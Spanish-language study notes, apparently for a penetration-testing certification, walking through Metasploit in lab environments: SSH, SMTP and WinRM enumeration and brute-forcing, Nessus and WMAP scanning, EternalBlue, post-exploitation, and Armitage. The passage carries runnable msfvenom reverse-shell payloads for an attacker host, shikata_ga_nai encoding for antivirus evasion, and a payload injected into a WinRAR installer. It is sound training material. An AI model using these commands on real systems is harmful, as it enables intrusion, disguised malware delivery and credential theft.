search type:auxiliary name:ssh
use auxiliary/scanner/ssh/ssh_version
options
run
```

```bash
[+] 192.127.196.3:22 - SSH server version: SSH-2.0-OpenSSH_7.9p1 Ubuntu-10 ( service.version=7.9p1 openssh.comment=Ubuntu-10 service.vendor=OpenBSD service.family=OpenSSH service.product=OpenSSH service.cpe23=cpe:/a:openbsd:openssh:7.9p1 os.vendor=Ubuntu os.family=Linux os.product=Linux os.version=19.04 os.cpe23=cpe:/o:canonical:ubuntu_linux:19.04 service.protocol=ssh fingerprint_db=ssh.banner )
# SSH-2.0-OpenSSH_7.9p1 and Ubuntu 19.04
```

> **`auxiliary/scanner/ssh/ssh_login`**

```bash
search ssh_login
use auxiliary/scanner/ssh/ssh_login
# for password authentication
options
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/common_passwords.txt
run
```

```bash
[+] 192.127.196.3:22 - Success: 'sysadmin:hailey' ''
[*] Command shell session 1 opened (192.127.196.2:37093 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'rooty:pineapple' ''
[*] Command shell session 2 opened (192.127.196.2:44935 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'demo:butterfly1' ''
[*] Command shell session 3 opened (192.127.196.2:39681 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'auditor:xbox360' ''
[*] Command shell session 4 opened (192.127.196.2:42273 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'anon:741852963' ''
[*] Command shell session 5 opened (192.127.196.2:44263 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'administrator:password1' ''
[*] Command shell session 6 opened (192.127.196.2:39997 -> 192.127.196.3:22)
[+] 192.127.196.3:22 - Success: 'diag:secret' ''
```

- Este módulo establece sesiones SSH:

![](assets/image-20230413143027661.png)

> **`auxiliary/scanner/ssh/ssh_enumusers`**

```bash
search type:auxiliary name:ssh
use auxiliary/scanner/ssh/ssh_enumusers
options
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
run
```

```bash
[+] 192.127.196.3:22 - SSH - User 'sysadmin' found
[+] 192.127.196.3:22 - SSH - User 'rooty' found
[+] 192.127.196.3:22 - SSH - User 'demo' found
[+] 192.127.196.3:22 - SSH - User 'auditor' found
[+] 192.127.196.3:22 - SSH - User 'anon' found
[+] 192.127.196.3:22 - SSH - User 'administrator' found
[+] 192.127.196.3:22 - SSH - User 'diag' found
```

#### [SMTP](../assessment-methodologies/3-enumeration/smtp-enum.md)

> [!example] Laboratorio
> [SMTP - Postfix Recon: Basics](https://www.attackdefense.com/challengedetails?cid=516)

```bash
ip -br -c a
setg RHOSTS 192.8.115.3
setg RHOST 192.8.115.3
workspace -a SMTP_ENUM
# Run a portscan to identify SMTP port, in this case is port 25
```

> **`auxiliary/scanner/smtp/smtp_enum`**

```bash
search type:auxiliary name:smtp
use auxiliary/scanner/smtp/smtp_enum
options
run
```

```bash
[+] 192.63.243.3:25 - 192.63.243.3:25 Users found: , admin, administrator, backup, bin, daemon, games, gnats, irc, list, lp, mail, man, news, nobody, postmaster, proxy, sync, sys, uucp, www-data
```

> **`auxiliary/scanner/smtp/smtp_version`**

```bash
search type:auxiliary name:smtp
use auxiliary/scanner/smtp/smtp_version
options
run
```

```bash
[+] 192.8.115.3:25 - 192.8.115.3:25 SMTP 220 openmailbox.xyz ESMTP Postfix: Welcome to our mail server.\x0d\x0a
```

## Escaneo de vulnerabilidades con MSF

Los módulos **Auxiliary** y **Exploit** de MSF pueden utilizarse para identificar vulnerabilidades inherentes en servicios, sistemas operativos y aplicaciones web.

- Útil en la fase de **Exploitation** del *pentest*.

> [!example] Entorno de laboratorio
> Se utilizará el entorno de laboratorio [Metasploitable3](https://github.com/rapid7/metasploitable3) para la demostración de escaneo de vulnerabilidades.

- **Metasploitable3** es una máquina virtual vulnerable desarrollada por Rapid7, pensada como objetivo para probar *exploits* con Metasploit.

> [!example]
> Puedes encontrar la instalación y configuración del laboratorio con Vagrant en [esta página](https://blog.syselement.com/home/home-lab/redteam/metasploitable3), *configurado con fines educativos*.

- La máquina atacante Kali Linux debe estar configurada en **la misma red local** que las máquinas virtuales de Metasploitable3.

Detecta los *hosts* activos en la red local desde la VM de Kali:

```bash
sudo nmap -sn 192.168.31.0/24
```

```bash
Nmap scan report for 192.168.31.139 # Linux target
Nmap scan report for 192.168.31.140 # Windows2008 target
```

- Ejecuta Metasploit:

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.168.31.140
setg RHOST 192.168.31.140
workspace -a VULN_SCAN_MS3
```

- La **versión del servicio** es una pieza de información clave para el escaneo de vulnerabilidades. Utiliza el comando **`db_nmap`** dentro de MSF:

```bash
db_nmap -sS -sV -O 192.168.31.140
```

```bash
[*] Nmap: 21/tcp    open  ftp Microsoft ftpd
[*] Nmap: 22/tcp    open  ssh OpenSSH 7.1 (protocol 2.0)
[*] Nmap: 80/tcp    open  http Microsoft IIS httpd 7.5
[*] Nmap: 135/tcp   open  msrpc Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3306/tcp  open  mysql MySQL 5.5.20-log
[*] Nmap: 3389/tcp  open  tcpwrapped
[*] Nmap: 4848/tcp  open  ssl/http Oracle GlassFish 4.0 (Servlet 3.1; JSP 2.3; Java 1.8)
[*] Nmap: 7676/tcp  open  java-message-service Java Message Service 301
[*] Nmap: 8009/tcp  open  ajp13 Apache Jserv (Protocol v1.3)
[*] Nmap: 8080/tcp  open  http Oracle GlassFish 4.0 (Servlet 3.1; JSP 2.3; Java 1.8)
[*] Nmap: 8181/tcp  open  ssl/http Oracle GlassFish 4.0 (Servlet 3.1; JSP 2.3; Java 1.8)
[*] Nmap: 8383/tcp  open  http Apache httpd
[*] Nmap: 9200/tcp  open  wap-wsp?
[*] Nmap: 49152/tcp open  msrpc Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc Microsoft Windows RPC
[...]
```

![db_nmap](assets/image-20230413200524969.png)

```bash
hosts
services
```

- Busca manualmente un *exploit* específico:
  - Comprueba si existen *exploits* para una **versión** concreta de un servicio:

```bash
search type:exploit name:iis
```

![search type:exploit name:iis](assets/image-20230413192845621.png)

```bash
search Sun GlassFish
```

- Verifica si un módulo funcionará sobre la versión específica del servicio:

```bash
use exploit/multi/http/glassfish_deployer
info

# Description:
#   This module logs in to a GlassFish Server (Open Source or
#   Commercial) using various methods (such as authentication bypass,
#   default credentials, or user-supplied login), and deploys a
#   malicious war file in order to get remote code execution. It has
#   been tested on Glassfish 2.x, 3.0, 4.0 and Sun Java System
#   Application Server 9.x. Newer GlassFish versions do not allow remote
#   access (Secure Admin) by default, but is required for exploitation.
```

```bash
set payload windows/meterpreter/reverse_tcp
options
# check the LHOST, LPORT, APP_RPORT, RPORT, PAYLOAD options
```

- Utiliza la herramienta [searchsploit](https://www.exploit-db.com/searchsploit) desde la terminal de Kali en lugar del comando `search` de MSF, filtrando únicamente los módulos *exploit* de Metasploit:

```bash
searchsploit "Microsoft Windows SMB" | grep -e "Metasploit"
```

![](assets/image-20230413194606641.png)

- De vuelta en `msfconsole`, comprueba si el servidor es vulnerable a MS17-010:

```bash
search eternalblue
use auxiliary/scanner/smb/smb_ms17_010
run
```

![](assets/image-20230413200558380.png)

```bash
use exploit/windows/smb/ms17_010_eternalblue
options
# always check Payload options
run
```

> [!info]
> [**metasploit-autopwn**](https://github.com/hahwul/metasploit-autopwn) — *plugin* de Metasploit para facilitar ataques de explotación y vulnerabilidades.
> - *Analiza la base de datos de Metasploit y proporciona una lista de módulos exploit utilizables para los servicios ya enumerados.*

- En una terminal de Kali:

```bash
wget https://raw.githubusercontent.com/hahwul/metasploit-autopwn/master/db_autopwn.rb
sudo mv db_autopwn.rb /usr/share/metasploit-framework/plugins/
```

- En `msfconsole`:

```bash
load db_autopwn
```

```bash
db_autopwn -p -t
# Enumerates exploits for each of the open ports
```

```bash
db_autopwn -p -t -PI 445
# Limit to only the 445 port
```

![db_autopwn -p -t -PI 445](assets/image-20230413202435550.png)

- En `msfconsole`, utiliza el comando **`analyze`** para analizar automáticamente el contenido de `msfdb` (*hosts* y servicios):

```
analyze
```

![analyze](assets/image-20230413202708057.png)

```bash
vulns
```

![vulns](assets/image-20230413202802181.png)

### Análisis de vulnerabilidades (VA) con [Nessus](https://www.offsec.com/metasploit-unleashed/working-with-nessus/)

> [!example]
> Puedes encontrar el [tutorial de instalación de **Nessus Essentials** aquí](https://blog.syselement.com/home/operating-systems/linux/tools/nessus).

- Los resultados de un escaneo de vulnerabilidades con Nessus pueden importarse en MSF para su análisis y explotación.
- La versión gratuita Nessus Essentials permite escanear hasta 16 direcciones IP.

Inicia Nessus Essentials en la VM de Kali, inicia sesión, crea un nuevo **Basic Network Scan** y ejecútalo.

Espera a que finalice el escaneo y exporta los resultados con el botón **Export / Nessus**.

![Nessus Essentials - Metasploitable3](assets/image-20230413222104319.png)

- Abre la terminal de `msfconsole` e importa los resultados de Nessus:
  - Revisa la información obtenida del escaneo con los comandos `hosts`, `services` y `vulns`:

```bash
workspace -a MS3_NESSUS
db_import /home/kali/Downloads/MS3_zph3t5.nessus
hosts
services
vulns
```

![](assets/image-20230413222333897.png)

```bash
vulns -p 445
```

![](assets/image-20230413222411974.png)

```bash
search cve:2017 name:smb
search MS12-020
search cve:2019 name:rdp
search cve:2015 name:ManageEngine
search PHP CGI Argument Injection
```

### Análisis de vulnerabilidades (VA) con [WMAP](https://www.offsec.com/metasploit-unleashed/wmap-web-scanner/)

> [!note]
> **WMAP** es un escáner de vulnerabilidades de aplicaciones web que permite realizar y automatizar la enumeración y el escaneo de servidores web desde Metasploit Framework.

- Disponible como *plugin* totalmente integrado en MSF.
- Utiliza los módulos *auxiliary* integrados en MSF.

> [!example] Laboratorio
> El laboratorio es el mismo de la sección anterior de enumeración HTTP con Metasploit: [Metasploit - Apache Enumeration Lab](https://www.attackdefense.com/challengedetails?cid=118).

```bash
ip -br -c a
	192.28.60.3
	# Target IP

service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.28.60.3
setg RHOST 192.28.60.3
workspace -a WMAP_SCAN
```

- Carga la extensión WMAP dentro de `msfconsole`:

```bash
load wmap
```

![load wmap](assets/image-20230415164951596.png)

- Añade el sitio en WMAP:

```bash
wmap_sites -a 192.28.60.3
```

- Especifica la URL objetivo:

```bash
wmap_targets -t http://192.28.60.3
```

```bash
wmap_sites -l
wmap_targets -l
```

- Muestra únicamente los módulos de MSF que podrán ejecutarse contra el objetivo:

```bash
wmap_run -t
```

- Ejecuta el **escaneo de vulnerabilidades de la aplicación web**:
  - Esto ejecutará todos los módulos habilitados contra el servidor web objetivo:

```bash
wmap_run -e
```

- *Analiza los resultados generados por WMAP.*

![wmap_run -t](assets/image-20230415165930386.png)

![wmap_run -e](assets/image-20230415170207090.png)

- Lista las vulnerabilidades detectadas por WMAP:

```bash
wmap_vulns -l
```

- Dado que los métodos permitidos son `POST`, `OPTIONS`, `GET` y `HEAD`, explota la vulnerabilidad utilizando el módulo `auxiliary/scanner/http/http_put` para subir un archivo al directorio `/data`:

> [!tip]
> Se puede subir y ejecutar un *payload* de *reverse shell* en el objetivo.

```bash
use auxiliary/scanner/http/http_put
options
set PATH /data/
set FILEDATA "File uploaded"
set FILENAME file.txt
run
```

![Metasploit - auxiliary/scanner/http/http_put](assets/image-20230415171358249.png)

- Comprueba si el archivo se ha subido correctamente:

```bash
curl http://192.28.60.3:80/data/file.txt
```

## [Ataques Client-Side](https://www.offsec.com/metasploit-unleashed/client-side-attacks/) con MSF

Un **ataque client-side** es una brecha de seguridad que ocurre en el lado del cliente.

- Las técnicas de ingeniería social aprovechan vulnerabilidades humanas.
- Requieren interacción del usuario para abrir documentos maliciosos o ejecutables portátiles (**`PEs`**).
- El *payload* se almacena en el sistema del cliente.
- Los atacantes deben prestar atención a la detección por parte de los antivirus.

> [!warning]
> ***Las soluciones antivirus modernas y avanzadas detectan y bloquean este tipo de payloads con mucha facilidad.***

### Payloads con [Msfvenom](https://www.offsec.com/metasploit-unleashed/msfvenom/)

> [!note]
> [**`msfvenom`**](https://www.kali.org/tools/metasploit-framework/#msfvenom) — generador y codificador (*encoder*) independiente de *payloads* de Metasploit.
> - **Ej.:** generar un *payload* malicioso de Meterpreter y transferirlo a un cliente objetivo; una vez ejecutado, se conectará de vuelta al *payload handler* y proporcionará acceso remoto.

- Lista los *payloads* disponibles:

```bash
msfvenom --list payloads
```

- Al generar un *payload* se debe especificar su nombre exacto:
  - Sistema operativo objetivo.
  - Arquitectura del sistema operativo objetivo (`x64`, `x86`, etc.).
  - Tipo de *payload*.
  - Protocolo utilizado para la conexión inversa (según los requisitos).

![](assets/image-20230415190726950.png)

**Ejemplo** de **Staged payload**:

- `windows/x64/meterpreter/reverse_tcp`

**Ejemplo** de **Non-Staged payload**:

- `windows/x64/meterpreter_reverse_https`

![](assets/image-20230415191239575.png)

- Genera un *payload* para Windows con `msfvenom`:

**Payload de 32 bits:**

```bash
msfvenom -a x86 -p windows/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -f exe > /home/kali/certs/ejpt/Windows_Payloads/payloadx86.exe

# LHOST = Attacker IP address
```

**Payload de 64 bits:**

```bash
msfvenom -a x64 -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -f exe > /home/kali/certs/ejpt/Windows_Payloads/payloadx64.exe
```

- Lista los formatos de salida disponibles:

```bash
msfvenom --list formats
```

```bash
Framework Executable Formats [--format <value>]
===============================================
    Name
    ----
    asp
    aspx
    aspx-exe
    axis2
    dll
    ducky-script-psh
    elf
    elf-so
    exe
    exe-only
    exe-service
    exe-small
    hta-psh
    jar
    jsp
    loop-vbs
    macho
    msi
    msi-nouac
    osx-app
    psh
    psh-cmd
    psh-net
    psh-reflection
    python-reflection
    vba
    vba-exe
    vba-psh
    vbs
    war

Framework Transform Formats [--format <value>]
==============================================
    Name
    ----
    base32
    base64
    bash
    c
    csharp
    dw
    dword
    go
    golang
    hex
    java
    js_be
    js_le
    nim
    nimlang
    num
    perl
    pl
    powershell
    ps1
    py
    python
    raw
    rb
    ruby
    rust
    rustlang
    sh
    vbapplication
    vbscript
```

- Genera un *payload* para Linux con `msfvenom`:

**Payload de 32 bits:**

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -f elf > /home/kali/certs/ejpt/Linux_Payloads/payloadx86
```

**Payload de 64 bits:**

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -f elf > /home/kali/certs/ejpt/Linux_Payloads/payloadx64
```

> [!tip]
> *La plataforma y la arquitectura se seleccionan automáticamente en función del payload elegido si no se especifican.*

![](assets/image-20230415192514206.png)

El método de transferencia hacia el sistema objetivo depende de la técnica de ingeniería social utilizada.

- **Ej.:** Se puede levantar un servidor web sencillo en el sistema atacante para servir los archivos de *payload* y configurar un *handler* para recibir la conexión inversa desde el sistema objetivo:

```bash
cd /home/kali/certs/ejpt/Windows_Payloads
sudo python -m http.server 8080
```

- Para gestionar un *payload* de `meterpreter` se necesita un *listener* adecuado que maneje la conexión inversa; en este caso, el módulo `multi/handler` de Metasploit:

```bash
msfconsole -q
```

```bash
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.31.128
set LPORT 1234
run
```

- Descarga el *payload* en el sistema Windows 2008 (en este caso una VM de laboratorio doméstico) desde este enlace:
  - `http://192.168.31.128:8080`
  - Ejecuta el *payload* `payloadx86.exe` en el objetivo.
- La sesión de `meterpreter` debería abrirse en la máquina atacante:

![](assets/image-20230415200856110.png)

Mismo ejemplo con el *payload* de Linux `linux/x86/meterpreter/reverse_tcp` ejecutado en la VM de Kali:

![](assets/image-20230415201253314.png)

### Codificación de Payloads (*Encoding*)

Las soluciones antivirus basadas en firmas pueden detectar archivos o ejecutables maliciosos. Las soluciones AV más antiguas pueden evadirse mediante la **codificación (*encoding*)** de los *payloads*.

> [!warning]
> *Este vector de ataque está obsoleto y apenas se utiliza hoy en día.* Puede funcionar en sistemas operativos heredados antiguos como Windows 7 o anteriores.

> [!note]
> La **codificación de payloads (*Payload Encoding*)** consiste en modificar el *shellcode* del *payload* *con el objetivo de cambiar su firma*.

- [La codificación no siempre evitará la detección](https://docs.rapid7.com/metasploit/encoded-payloads-bypassing-anti-virus).

> [!note]
> El **Shellcode** es el código utilizado habitualmente como *payload* de explotación que proporciona una *command shell* remota en el sistema objetivo.

```bash
msfvenom --list encoders
```

![msfvenom --list encoders](assets/image-20230415212307184.png)

- Dos *encoders* excelentes son **`cmd/powershell_base64`** y **`x86/shikata_ga_nai`**.

#### Payload de Windows

- Genera un *payload* de Windows x86 y codifícalo con `shikata_ga_nai`:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -e x86/shikata_ga_nai -f exe > /home/kali/certs/ejpt/Windows_Payloads/encodedx86.exe
```

![msfvenom shikata_ga_nai Win](assets/image-20230415213830109.png)

- El *payload* puede codificarse tantas veces como se desee aumentando el número de iteraciones.
- Cuantas más iteraciones, mayores probabilidades de evadir un antivirus. Utiliza la opción **`-i`**:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -i 10 -e x86/shikata_ga_nai -f exe > /home/kali/certs/ejpt/Windows_Payloads/encodedx86.exe
```

![](assets/image-20230415213941131.png)

#### Payload de Linux

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -i 10 -e x86/shikata_ga_nai -f elf > /home/kali/certs/ejpt/Linux_Payloads/encodedx86    
```

![msfvenom shikata_ga_nai Linux](assets/image-20230415213215234.png)

- Prueba cada uno de los *payloads* generados anteriormente, igual que en el caso previo:

```bash
cd /home/kali/certs/ejpt/Windows_Payloads
sudo python -m http.server 8080
msfconsole -q

use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.31.128
set LPORT 1234
run
```

![](assets/image-20230415213745031.png)

> [!tip]
> Los antivirus modernos detectan y bloquean el *payload* codificado en cuanto comienza la descarga:
>
> ![](assets/image-20230415214414552.png)

### Inyección de Payloads en ejecutables PE

> [!note]
> **Windows Portable Executable** (**PE**) *es un formato de archivo para ejecutables, código objeto, DLLs y otros archivos utilizado en sistemas operativos Windows de 32 y 64 bits.*

- Descarga un ejecutable portátil (*Portable Executable*), **ej.:** [WinRAR](https://www.win-rar.com/download.html).
- Los *payloads* pueden inyectarse en archivos PE con `msfvenom` usando las opciones **`-x`** y **`-k`**:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.31.128 LPORT=1234 -e x86/shikata_ga_nai -i 10 -f exe -x winrar-x32-621.exe > /home/kali/certs/ejpt/Windows_Payloads/winrar.exe
```

![](assets/image-20230415220833685.png)

```bash
cd /home/kali/certs/ejpt/Windows_Payloads
sudo python -m http.server 8080
msfconsole -q

use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.31.128
set LPORT 1234
run
```

- Transfiere y ejecuta el archivo `winrar.exe` en el sistema operativo objetivo.
- Se conserva la descripción del archivo, pero no su funcionalidad original.

![](assets/image-20230415221016113.png)

![](assets/image-20230415221130544.png)

- Continúa con el módulo de *Post Exploitation* para migrar el proceso a otro dentro de la sesión de `meterpreter`:

```bash
run post/windows/manage/migrate
```

![](assets/image-20230415221432202.png)

### Automatización con [Resource Scripts](https://www.offsec.com/metasploit-unleashed/writing-meterpreter-scripts/)

Las tareas y comandos repetitivos pueden automatizarse mediante **MSF resource scripts** (similares a los *batch scripts*).

- Casi cualquier comando de MSF puede automatizarse.

```bash
ls -al /usr/share/metasploit-framework/scripts/resource
```

![/usr/share/metasploit-framework/scripts/resource](assets/image-20230415222643575.png)

**Ejemplo 1**

- *Automatiza el proceso de configurar un handler para los payloads generados*, creando un nuevo archivo `handler.rc`:

```bash
nano handler.rc

# Insert the following lines
# by specifying the commands sequentially

use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.31.128
set LPORT 1234
run

# Save it and exit
```

- Carga y ejecuta el *resource script* en `msfconsole`:

```bash
msfconsole -q -r handler.rc
```

![msfconsole -q -r handler.rc](assets/image-20230415223258567.png)

**Ejemplo 2**

```bash
nano portscan.rc

# Insert the following lines
# by specifying the commands sequentially

use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.31.131
run

# Save it and exit
```

```bash
msfconsole -q -r portscan.rc
```

![msfconsole -q -r portscan.rc](assets/image-20230415223936432.png)

**Ejemplo 3**

```bash
nano db_status.rc

db_status
workspace
workspace -a TEST
```

```bash
msfconsole -q -r db_status.rc
```

![](assets/image-20230415224235665.png)

> [!tip]
> Carga un *resource script* desde dentro de `msfconsole` utilizando el comando **`resource`**.

```bash
resource /home/kali/certs/ejpt/resource_scripts/handler.rc
```

- Los comandos introducidos en una nueva sesión de `msfconsole` pueden exportarse a un nuevo *resource script*:

```bash
makerc /home/kali/certs/ejpt/resource_scripts/portscan2.rc
```

![](assets/image-20230415224836969.png)

## [Explotación](https://www.offsec.com/metasploit-unleashed/exploits/) con MSF

### HFS (HTTP File Server)

Un **HFS** (HTTP File Server) es un servidor web para compartir archivos y documentos.

- Rejetto HFS — servidor HTTP de archivos gratuito y *open-source*.

> [!example]
> [HFS - MSF Exploit](3-metasploit/hfs-msf-exp.md)

### SMB - MS17-010 EternalBlue

- [CVE-2017-0144](https://nvd.nist.gov/vuln/detail/CVE-2017-0144)
- [EternalBlue VA](../assessment-methodologies/4-va.md#eternalblue)
  - **EternalBlue** aprovecha una vulnerabilidad en el protocolo SMBv1 de Windows.
  - El parche se publicó en marzo de 2017.

> [!example]
> Consulta el [Lab 2 - Eternal Blue aquí](1-system-attack/windows-attacks/smb-psexec.md).

- Algunos comandos útiles de MSF de mi laboratorio doméstico (`Kali VM + Win 2008_R2 Server`):

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.168.31.131
setg RHOST 192.168.31.131
workspace -a EternalBlue

db_nmap -sS -sV -O 192.168.31.131
```

```bash
search type:auxiliary EternalBlue
use auxiliary/scanner/smb/smb_ms17_010
options
run

search type:exploit EternalBlue
use exploit/windows/smb/ms17_010_eternalblue
options
run
```

### WinRM

- Identifica usuarios de WinRM con MSF y explota WinRM obteniendo credenciales de acceso.
- El puerto HTTP predeterminado de WinRM es **`5985`** y el puerto HTTPS es **`5986`**.

> [!example]
> [WinRM Attack lab](1-system-attack/windows-attacks/winrm.md)

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.27.173
setg RHOST 10.2.27.173
workspace -a WinRM

db_nmap -sS -sV -O -p- 10.2.27.173
# Port 5985 is set up for WinRM
```

```bash
search type:auxiliary winrm
use auxiliary/scanner/winrm/winrm_auth_methods
options
run

# Brute force WinRM login
search winrm_login
use auxiliary/scanner/winrm/winrm_login
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt

search winrm_cmd
use auxiliary/scanner/winrm/winrm_cmd
set USERNAME administrator
set PASSWORD tinkerbell
set CMD whoami
run
```

![](assets/image-20230416114857268.png)

```bash
search winrm_script
use exploit/windows/winrm/winrm_script_exec
set USERNAME administrator
set PASSWORD tinkerbell
set FORCE_VBS true
exploit
```

### Apache Tomcat

[**`Apache Tomcat`**](https://tomcat.apache.org/) es un servidor web de *servlets* Java gratuito y *open-source*, *diseñado para alojar sitios y aplicaciones web dinámicas desarrolladas en **Java***.

- El puerto TCP predeterminado de Tomcat es **`8080`**.
- El servidor web Apache tradicional, en cambio, aloja aplicaciones web HTML/PHP.
- Apache Tomcat < **`v.8.5.23`** es vulnerable a un *JSP Upload Bypass / RCE*.

> [!example]
> [Tomcat - MSF Exploit](3-metasploit/tomcat-msf-exp.md)

### FTP

[**`vsftpd`**](https://security.appspot.com/vsftpd.html) es un servidor FTP para Unix.

- vsftpd **`v.2.3.4`** es vulnerable a una vulnerabilidad de ejecución de comandos (*command execution*).

> [!example]
> [FTP - MSF Exploit](3-metasploit/ftpd-msf-exp.md)

### SAMBA

**`Samba`** es la implementación de SMB para Linux.

- Samba **`v.3.5.0`** es vulnerable a una vulnerabilidad de RCE (*Remote Code Execution*).

> [!example]
> [Samba - MSF Exploit](3-metasploit/samba-msf-exp.md)

### SSH

**`libssh`** es una librería en C que implementa el protocolo SSHv2.

- El puerto TCP predeterminado de **`SSH`** es **`22`**.
- libssh **`v.0.6.0 - 0.8.0`** es vulnerable a un fallo de *authentication bypass*.

> [!example]
> [SSH - MSF Exploit](3-metasploit/ssh-msf-exp.md)

### SMTP

[**`Haraka`**](https://haraka.github.io/) es un servidor SMTP *open-source* de alto rendimiento desarrollado en `Node.js`.

- El puerto TCP predeterminado de **`SMTP`** es **`25`**.
  - Otros puertos TCP habituales son **`465`** y **`587`**.
- Haraka anterior a **`v.2.8.9`** es vulnerable a *command injection*.

> [!example]
> [SMTP - MSF Exploit](3-metasploit/smtp-msf-exp.md)

## [Post Exploitation](https://www.offsec.com/metasploit-unleashed/msf-post-exploitation/) con MSF

> [!note]
> **Post Exploitation** es el proceso de obtener más información o acceso adicional a la red interna del objetivo tras la fase de explotación inicial, utilizando diversas técnicas como:
> - **Enumeración local** (*local enumeration*)
> - [**Privilege escalation**](https://www.offsec.com/metasploit-unleashed/privilege-escalation/)
> - **Mantener acceso persistente** (*maintaining persistent access*)
> - [**Pivoting**](https://www.offsec.com/metasploit-unleashed/pivoting/)
> - **Volcado de hashes** (*dumping hashes*)
> - **Borrado de huellas** (*covering tracks*)

MSF proporciona numerosos módulos de *post-exploitation*.

> [!note]
> **Persistence** consiste en técnicas utilizadas por los adversarios *para mantener el acceso a los sistemas tras reinicios, cambios de credenciales u otras interrupciones*.

> [!note]
> **[Keylogging](https://www.offsec.com/metasploit-unleashed/keylogging/)** es la acción de *registrar o capturar de forma oculta las pulsaciones de teclas introducidas en un sistema objetivo*.

> [!note]
> **Pivoting** es una técnica de *post-exploitation* que consiste en utilizar un *host* comprometido —un **`foothold`** / **`plant`** (punto de apoyo)— para atacar otros sistemas en su red interna privada.

### Fundamentos - [Meterpreter](https://www.offsec.com/metasploit-unleashed/about-meterpreter/)

- Facilita la ejecución de comandos del sistema, la navegación por el sistema de archivos y el *keylogging*.
- Permite cargar *scripts* y *plugins* personalizados de forma dinámica.

> [!tip]
> **MSF dispone de varios tipos de *payloads* de `Meterpreter` según el entorno objetivo.**

> [!example]
> Consulta los [Meterpreter Labs](3-metasploit/meterpreter-msf.md) para ver ejemplos de comandos y técnicas de `Meterpreter`, así como cómo actualizar *shells* estándar a sesiones de Meterpreter.

### Módulos de Post Exploitation en Windows

Los módulos de *post-exploitation* de MSF para Windows pueden utilizarse para:

- Enumerar privilegios de usuario, usuarios con sesión iniciada, programas instalados, antivirus, equipos unidos a un dominio, parches instalados y recursos compartidos (*shares*).
- Detectar si el entorno es una máquina virtual (*VM check*).

> [!note]
> Los **Windows Event Logs**, accesibles mediante el `Event Viewer` en Windows, se clasifican en:
> - `Application logs` — inicios de aplicaciones, cierres inesperados (*crashes*), etc.
> - `System logs` — arranques del sistema, reinicios, etc.
> - `Security logs` — cambios de contraseña, fallos y éxitos de autenticación, etc.

Limpiar los *event logs* es una parte relevante de la evaluación del sistema.

> [!example]
> Consulta los [laboratorios de Windows Post Exploitation con MSF](3-metasploit/win-post-msf.md) con técnicas de **post-exploitation** para diversos *servicios de Windows*.

### Módulos de Post Exploitation en Linux

Los módulos de *post-exploitation* de MSF para Linux pueden utilizarse para:

- Enumerar la configuración del sistema, variables de entorno, configuración de red e historial de usuarios.
- Detectar si el entorno es una máquina virtual (*VM check*).

> [!example]
> Consulta los [laboratorios de Linux Post Exploitation con MSF](3-metasploit/linux-post-msf.md) con técnicas de **post-exploitation** para diversos *servicios Unix*.

## [Armitage](https://www.offsec.com/metasploit-unleashed/armitage/) - Interfaz gráfica de MSF

> [!note]
> **Armitage** es una interfaz gráfica (*front-end* GUI) basada en Java para MSF.

- Automatiza el escaneo de puertos, la explotación y la *post-exploitation*.
- Visualiza objetivos.
- Requiere que `msfdb` y sus servicios estén en ejecución.
- Viene preinstalado en Kali Linux.

> [!example] Port Scanning & Enumeration With Armitage - laboratorio de INE
> - Máquina víctima 1: `10.2.21.86`
> - Máquina víctima 2: `10.2.25.150`

```bash
service postgresql start && msfconsole -q
db_status
	[*] Connected to msf. Connection type: postgresql.

# Open a new tab and start Armitage
armitage
# Answer "YES" for the RPC server
```

![Armitage](assets/image-20230422172326118.png)

- **Hosts - Add Hosts**:
  - Añade la IP de la víctima 1.
  - Etiquétala como `Victim 1`.
- Haz clic derecho sobre el objetivo y selecciona **Scan**.

![](assets/image-20230422172731476.png)

- Comprueba la pestaña **Services**.
- Ejecuta un **Nmap Scan** desde el menú **Hosts**.

![](assets/image-20230422173026361.png)

- Comprueba **Services**.

![](assets/image-20230422173127590.png)

### Explotación

- Busca `rejetto` y lanza el módulo *exploit*:

![](assets/image-20230422173456328.png)

![](assets/image-20230422173621170.png)

- Intenta **Dump Hashes** mediante el método `registry method`:

![Metasploit - post/windows/gather/smart_hashdump](assets/image-20230422174938564.png)

- Los *hashes* guardados pueden consultarse en el menú **View - Loot**:

```bash
